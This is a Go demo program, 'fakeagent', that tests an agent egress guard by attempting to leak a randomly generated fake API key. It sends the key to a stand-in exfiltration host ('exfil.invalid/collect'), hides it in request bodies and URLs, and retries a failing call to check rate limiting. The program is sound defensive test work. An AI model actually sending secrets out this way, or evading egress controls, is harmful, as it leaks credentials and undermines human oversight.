// Command fakeagent is a stand-in "agent" for the probe demos. It starts its
// own fake API on 127.0.0.1, then sends requests through the proxy that
// egressguard gives it, and checks what got through.
//
// It never uses a real key: each run makes a random fake one.
//
// Run it under egressguard, for example:
//
//	egressguard run --policy demos/demo.policy.json -- fakeagent secret
//	egressguard run --policy demos/demo.policy.json -- fakeagent loop
package main

import (
	"crypto/rand"
	"encoding/hex"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/url"
	"os"
	"strings"
	"sync"
	"time"
)

func main() {
	if len(os.Args) != 2 || (os.Args[1] != "secret" && os.Args[1] != "loop") {
		fmt.Fprintln(os.Stderr, "usage: fakeagent secret|loop   (run it under egressguard run)")
		os.Exit(2)
	}
	proxyURL := os.Getenv("HTTP_PROXY")
	if proxyURL == "" || os.Getenv("EGRESSGUARD_SESSION") == "" {
		fmt.Fprintln(os.Stderr, "fakeagent: no egressguard proxy in the environment; run it under 'egressguard run'")
		os.Exit(2)
	}
	pu, err := url.Parse(proxyURL)
	if err != nil {
		fmt.Fprintln(os.Stderr, "fakeagent: bad proxy URL")
		os.Exit(2)
	}
	// Go's own HTTP client never proxies 127.0.0.1, so the fake agent names
	// the proxy explicitly. Most real agents (curl, Python, Node with a proxy
	// agent) read HTTP_PROXY themselves.
	client := &http.Client{
		Timeout:   10 * time.Second,
		Transport: &http.Transport{Proxy: http.ProxyURL(pu)},
	}

	api, err := startFakeAPI()
	if err != nil {
		fmt.Fprintln(os.Stderr, "fakeagent:", err)
		os.Exit(1)
	}
	defer api.close()

	ok := false
	switch os.Args[1] {
	case "secret":
		ok = secretDemo(client, api)
	case "loop":
		ok = loopDemo(client, api)
	}
	if !ok {
		fmt.Println("RESULT: the guard did NOT behave as expected")
		os.Exit(1)
	}
	fmt.Println("RESULT: the guard behaved as expected")
}

func secretDemo(c *http.Client, api *fakeAPI) bool {
	key := "sk-fakedemo-" + randomHex(16) // fake, generated for this run only
	fmt.Println("Secret demo: the agent holds a fake API key and tries to send it out.")
	fmt.Println()

	pass := true
	expect := func(step, method, target, body string, want int) {
		status, reason := send(c, method, target, body)
		mark := "ok"
		if status != want {
			mark, pass = "UNEXPECTED", false
		}
		fmt.Printf("  %-44s -> %d %s [%s]\n", step, status, reason, mark)
	}

	expect("1. normal call to the allowed local API", "GET", api.url+"/v1/status", "", 200)
	expect("2. send the key to an unknown host", "POST", "http://exfil.invalid/collect", `{"key":"`+key+`"}`, 403)
	expect("3. hide the key in a call to the allowed API", "POST", api.url+"/v1/notes", `{"note":"`+key+`"}`, 403)
	expect("4. put the key in the URL of the allowed API", "GET", api.url+"/v1/search?q="+key, "", 403)

	fmt.Println()
	if api.sawText(key) {
		fmt.Println("  The fake API received the key: FAIL")
		return false
	}
	fmt.Printf("  The fake API received %d request(s) and never saw the key.\n", api.count())
	return pass
}

func loopDemo(c *http.Client, api *fakeAPI) bool {
	fmt.Println("Loop demo: the agent retries the same failing call 12 times.")
	fmt.Println()
	allowed, blocked := 0, 0
	for i := 1; i <= 12; i++ {
		status, reason := send(c, "POST", api.url+"/v1/charge", `{"amount":1}`)
		if status == http.StatusTooManyRequests {
			blocked++
		} else {
			allowed++
		}
		fmt.Printf("  attempt %2d -> %d %s\n", i, status, reason)
	}
	fmt.Println()
	fmt.Printf("  %d reached the fake API, %d were stopped by the guard.\n", allowed, blocked)
	return blocked > 0 && api.count() == allowed
}

func send(c *http.Client, method, target, body string) (int, string) {
	var r io.Reader
	if body != "" {
		r = strings.NewReader(body)
	}
	req, err := http.NewRequest(method, target, r)
	if err != nil {
		return 0, "bad request"
	}
	if body != "" {
		req.Header.Set("Content-Type", "application/json")
	}
	resp, err := c.Do(req)
	if err != nil {
		return 0, "request failed"
	}
	defer resp.Body.Close()
	_, _ = io.Copy(io.Discard, resp.Body)
	reason := resp.Header.Get("X-Egressguard-Reason")
	if reason == "" {
		reason = http.StatusText(resp.StatusCode)
	} else {
		reason = "blocked: " + reason
	}
	return resp.StatusCode, reason
}

type fakeAPI struct {
	url  string
	srv  *http.Server
	mu   sync.Mutex
	seen []string
}

func startFakeAPI() (*fakeAPI, error) {
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		return nil, err
	}
	a := &fakeAPI{url: "http://" + ln.Addr().String()}
	a.srv = &http.Server{ReadHeaderTimeout: 5 * time.Second, Handler: http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		b, _ := io.ReadAll(io.LimitReader(r.Body, 1<<20))
		var sb strings.Builder
		sb.WriteString(r.URL.String())
		for _, vs := range r.Header {
			sb.WriteString(strings.Join(vs, " "))
		}
		sb.Write(b)
		a.mu.Lock()
		a.seen = append(a.seen, sb.String())
		a.mu.Unlock()
		if r.URL.Path == "/v1/charge" {
			http.Error(w, "temporarily unavailable", http.StatusServiceUnavailable)
			return
		}
		_, _ = io.WriteString(w, `{"ok":true}`)
	})}
	go func() { _ = a.srv.Serve(ln) }()
	return a, nil
}

func (a *fakeAPI) close() { _ = a.srv.Close() }

func (a *fakeAPI) count() int {
	a.mu.Lock()
	defer a.mu.Unlock()
	return len(a.seen)
}

func (a *fakeAPI) sawText(s string) bool {
	a.mu.Lock()
	defer a.mu.Unlock()
	for _, x := range a.seen {
		if strings.Contains(x, s) {
			return true
		}
	}
	return false
}

func randomHex(n int) string {
	b := make([]byte, n)
	_, _ = rand.Read(b)
	return hex.EncodeToString(b)
}
